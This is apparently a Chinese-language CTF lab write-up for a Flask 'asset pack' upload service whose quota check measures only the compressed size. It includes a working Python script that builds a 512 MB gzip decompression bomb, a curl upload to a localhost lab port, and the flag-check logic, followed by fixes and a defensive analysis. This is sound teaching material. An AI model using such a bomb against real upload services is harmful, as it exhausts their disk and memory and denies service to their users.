# 29 素材打包 WriteUp

## 1. 关卡信息

- 系统：Quire Docs
- 栈：Python 3.12 / Flask 3.0.3 / tarfile（gzip）/ SQLite
- 容器端口：18329（宿主机）→ 8000（容器）
- 镜像名：upload-labs-next/quire-29:1
- flag：/flag（444 root），由 PALA_FLAG > FLAG > LAB_FLAG 注入；判定接口 GET /api/check 在资源耗尽事件成立后返回标记内容（见第 7 节）

## 2. 环境与启动

```bash
cd upload-labs-next/systems/quire-docs/levels/29-asset-pack
docker compose -f docker/docker-compose.yaml up -d --build
```
依赖：flask==3.0.3、gunicorn==22.0.0 及传递依赖，src/wheels/ 离线安装。
隔离与资源上限：仅绑定 127.0.0.1:18329；mem_limit 512m；cpus 0.5；解包作业区 /extract 是 96 MB tmpfs（compose tmpfs 挂载）；上传门 10 MB（压缩包大小）；单作业解包时限 20 秒（应用内 deadline）。

## 3. 业务链路

「素材打包」上传 .tar.gz → 服务端按压缩包大小过配额门 → 在隔离作业区流式解包并统计体积 → 重新打包供下载 → 首页作业表展示压缩/展开大小、文件数、耗时、状态与错误日志；/api/quota 输出作业区容量与累计统计；/api/check 按作业记录判定资源耗尽是否发生，成立则返回 /flag 内容。

## 4. 相关源码

关键文件：src/app.py。

- api_pack()（约 100–175 行），脆弱点：
```python
compressed_size = os.path.getsize(archive_path)
# 配额门：按上传的压缩包大小放行（脆弱点：未估计展开体积）
if compressed_size > UPLOAD_GATE:
    ...
```
- 解包循环手工流式拷贝，逐块检查 deadline；QuotaExceeded 与 OSError/TarError 都归入失败态，错误信息中立（"作业区配额超限或归档损坏"）。
- safe_member_path() 拒绝绝对路径与 ..（本关考点不是穿越，提前收掉避免混入其他考点）。
- 配额统计：/api/quota 用 os.statvfs(EXTRACT_ROOT) 读 tmpfs 真实容量与剩余。

## 5. 根因

一句话：配额门只看 gzip 压缩后的上传大小，解压后的体积没有任何上限估计；高压缩比归档（本测试用 512 MB 全零数据，压缩后 521917 字节，压缩比约 1028 倍）以不到 1 MB 的体积通过 10 MB 的门，解包阶段才暴露真实体积。

## 6. 复现步骤

本关验收按 LEVEL-SPECS「特殊关卡的独立成功标准」第 29 条执行：记录压缩与展开大小、资源上限、CPU/内存/磁盘用量、超时与服务存活；安全包成功，异常包只触发隔离配额错误。checks/solve.sh 实测记录（2026-12-08）：

| 项目 | 数值 |
|---|---|
| 炸弹压缩大小 | 521917 字节（< 10 MB 门） |
| 炸弹声明展开大小 | 536870912 字节（512 MB） |
| 压缩比 | 约 1028 倍 |
| 实际写入后停止 | 100139008 字节（≈95.5 MB，tmpfs 96 MB 上限处） |
| 服务端耗时 | 303 ms；HTTP 总耗时 0.38 s（远低于 20 s deadline 与 30 s 断言线） |
| 资源上限 | mem 512m / cpus 0.5 / tmpfs 96 MB（docker inspect 断言） |
| 服务存活 | healthz 200；OOMKilled=false；Running=true；炸弹后正常包仍可完成 |
| 作业区回收 | 失败后清理作业目录，statvfs 剩余恢复 100663296 字节 |

1. 正常包（3 个小文件）：status=done，重打包下载可解开且文件齐全。
2. 炸弹包：
```bash
python3 - <<'PY'
import tarfile
chunk = b'0' * (1024 * 1024)
class Z:
    def __init__(s, total): s.left = total
    def read(s, n=-1):
        if s.left <= 0: return b''
        n = min(n if n > 0 else s.left, s.left, 1024 * 1024)
        s.left -= n
        return chunk[:n]
with tarfile.open('bomb.tar.gz', 'w:gz', compresslevel=9) as t:
    i = tarfile.TarInfo(name='zeros.bin'); i.size = 512 * 1024 * 1024
    t.addfile(i, Z(512 * 1024 * 1024))
PY
curl -F 'archive=@bomb.tar.gz' http://127.0.0.1:18329/api/pack
# {"status":"failed","error":"作业区配额超限或归档损坏","written_size":100139008,...}
```
3. 生存性复核：healthz、docker inspect State.OOMKilled、随后正常包再次成功。
4. 判定接口：
```bash
curl -s http://127.0.0.1:18329/api/check
# 未触发：403 {"ok":false,"reason":"尚未观察到作业区资源耗尽事件"}
# 炸弹作业后：200 {"ok":true,"job_id":N,"flag":"<注入的 flag>"}
```

## 7. 判定与验证（check → flag）

本关仍按资源耗尽考点验收：脚本 check（`checks/script_check.sh`，等价执行 `checks/solve.sh`）断言服务健康、端口仅绑回环、容器非特权且受 512 MB / 0.5 CPU 限制、96 MB tmpfs 作业区（平台运行时不挂 tmpfs 时由应用内 96 MB 软配额兜底）、普通包成功与下载、恶意包不突破配额、不 OOM、超限后回收、重置后作业清空。第 6 节记录了每项量化结果。

平台的 flag 提交通过应用内判定接口完成，不改 Palaestra 源码：

- `GET /api/check` 查询作业表，存在 `status='failed'`、`written_size >= 64 MB` 且 `written_size / compressed_size >= 100` 的作业时，读取 `/flag` 并返回 `{"ok":true,"flag":"..."}`；否则 403。
- 正常包（status=done）与损坏包（written_size=0）都不满足条件；重置后作业清空，接口回到 403。checks/solve.sh 对这三态均有断言。
- 题面已注明判定方式；玩家把返回的标记提交到平台即可。

### 验证与结果

1. 首版在 finally 里先 rmtree 再打包，成功作业的下载包为空；调整为成功时先重打包再清理。
2. 下载路由按 job_id 猜包名与按 token 生成不一致，增加 pack_name 列落库。
3. 断言写法：heredoc 不能嵌在 check_true 的 $() 参数里（bash 语法错误）；长路径验收改为下载重打包后在宿主用 tarfile 校验内容。
4. gzip 全零数据在 tmpfs 上写满 96 MB 仅需约 300 ms，磁盘配额错误远早于 20 s 期限触发；如需演示纯 CPU 耗尽需换非零随机数据（本关不测，时限断言保留兜底）。

## 8. 修复建议

1. 配额门改为估计展开体积：先流式扫一遍成员头累加 size（或边解边累计），超过上限即拒。
2. 解包目录挂有容量上限的 tmpfs（本关已具备，作为隔离兜底而非唯一防线）；应用内同时按已写入字节强制 96 MB 软配额，保证没有 tmpfs 挂载的平台运行环境也得到一致的失败判定。
3. 限制成员数量、单文件大小与解包时限；失败即清理作业目录。

## 9. 与真实来源的差异声明

本关在 LEVEL-SPECS 中标为 S/资源耗尽（自建考点），没有具体可核漏洞版本。「tarfile 超长路径 255 字节截断」在规格中明确「没有对应 Python tarfile 版本证据前不得称已复现」：本关在 Python 3.12 tarfile（默认 PAX 格式）下实测 173 字符深路径成员完整解出、内容不截断，未观察到任何 255 字节截断行为，因此该子考点标为「未复现（无证据）」，不进入题面。本关不声称复现任何 CVE。

**判定方式差异**：原规格为「无 flag 捕获路径」；按用户决定改为应用内 check → flag：接口只在资源耗尽作业记录成立后返回 `/flag`，不改变资源耗尽本身的验收口径，也不修改平台源码。

**平台部署差异**：Palaestra 直接以镜像启动容器，不挂 compose 里的 tmpfs。若只依赖 tmpfs，炸弹包在平台实例上会写满全部 512 MB 后显示 `done`，`/api/check` 永远 403。因此解包循环内增加了 96 MB 软配额：累计写入达到上限即抛 `QuotaExceeded`，作业记为 failed，`/api/check` 在平台实例上同样成立。本地 compose 仍保留 tmpfs 作为第一道隔离，软配额是确定性兜底，不替代资源耗尽考点。

## 10. 检测与防御视角

- 上传门与解包门的度量必须同一量纲（都以解压后字节计）。
- 隔离区（tmpfs + 时限 + 容量）把耗尽的影响限制在单作业，本关即是这种隔离的演示：炸弹失败而服务不垮。
